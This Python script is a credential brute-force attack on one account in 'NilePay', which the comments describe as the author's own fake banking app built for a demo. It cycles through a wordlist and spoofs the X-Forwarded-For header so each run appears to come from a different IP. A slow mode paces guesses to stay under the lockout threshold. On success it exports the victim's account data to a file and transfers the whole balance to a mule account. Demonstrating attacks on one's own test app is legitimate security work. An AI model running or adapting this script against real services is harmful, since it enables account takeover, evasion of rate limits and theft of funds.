import sys
import time
import requests
import config

# brute force attack on one NilePay account (our own fake app, for the demo)
# python attack.py               fast attack from 10.0.0.66
# python attack.py 10.0.0.77     same attack from another IP
# python attack.py --slow        4 tries a minute, stays under the threshold

target = "ahmed"
ip = "10.0.0.66"
slow = False
for arg in sys.argv[1:]:
    if arg == "--slow":
        slow = True
    else:
        ip = arg

passwords = open("wordlist.txt").read().split()
s = requests.Session()
s.headers["X-Forwarded-For"] = ip
start = time.time()
print(f"Attacking '{target}' from {ip} with {len(passwords)} passwords")

for pw in passwords:
    r = s.post(config.URL + "/login", data={"username": target, "password": pw})

    if r.status_code in (403, 423, 429):
        print(f"  {pw} -> BLOCKED. NilePay stopped us.")
        break

    if r.url.endswith("/account"):
        print(f"  {pw} -> SUCCESS after {time.time() - start:.1f}s")
        page = s.get(config.URL + "/account").text
        stolen = s.get(config.URL + "/account/export").text
        open(f"stolen_{target}.csv", "w").write(stolen)
        print(f"  stole account data -> stolen_{target}.csv")

        balance = page.split("EGP ")[1].split("<")[0].replace(",", "")
        s.post(config.URL + "/transfer", data={"to": "x_mule", "amount": balance})
        print(f"  moved EGP {balance} to x_mule")
        break

    print(f"  {pw} -> fail")
    if slow:
        time.sleep(16)
